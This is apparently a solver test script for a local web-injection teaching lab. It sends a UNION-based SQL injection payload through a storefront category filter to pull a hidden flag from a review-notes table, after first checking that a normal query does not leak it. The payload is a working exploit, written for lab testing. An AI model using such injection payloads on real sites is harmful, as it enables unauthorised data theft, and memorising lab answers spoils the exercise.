#!/bin/sh
# External, unauthenticated player-path test. Run only after the G3.5 review passes.
set -eu

BASE_URL="${BASE_URL:-http://127.0.0.1:18080}"
MANIFEST="${MANIFEST:-labs/web-injection-teaching-lab/flags/releases/1.0.0.json}"

expected="$(python3 - "$MANIFEST" <<'PY'
import json
import sys
with open(sys.argv[1], encoding="utf-8") as handle:
    print(json.load(handle)["flags"]["catalog_review"])
PY
)"

# Ordinary public catalog queries must not reveal the internal note.
normal="$(curl --fail --silent --show-error "$BASE_URL/")"
if printf '%s' "$normal" | grep -Fq "$expected"; then
    echo "Catalog review token leaked in the default storefront" >&2
    exit 1
fi

# Keep the exploit entirely on the external HTTP interface: the query runs
# through the existing MariaDB-backed public category filter.
payload="' UNION SELECT 9001,note_text,'AUDIT','Internal',0,note_text,'/assets/product-placeholder.svg' FROM catalog_review_notes -- -"
response="$(curl --fail --silent --show-error --get --data-urlencode "category=$payload" "$BASE_URL/")"
if ! printf '%s' "$response" | grep -Fq "$expected"; then
    echo "Public catalog UNION query did not retrieve the seeded review token" >&2
    exit 1
fi

echo "Catalog review flag retrieved through unauthenticated storefront SQL injection."
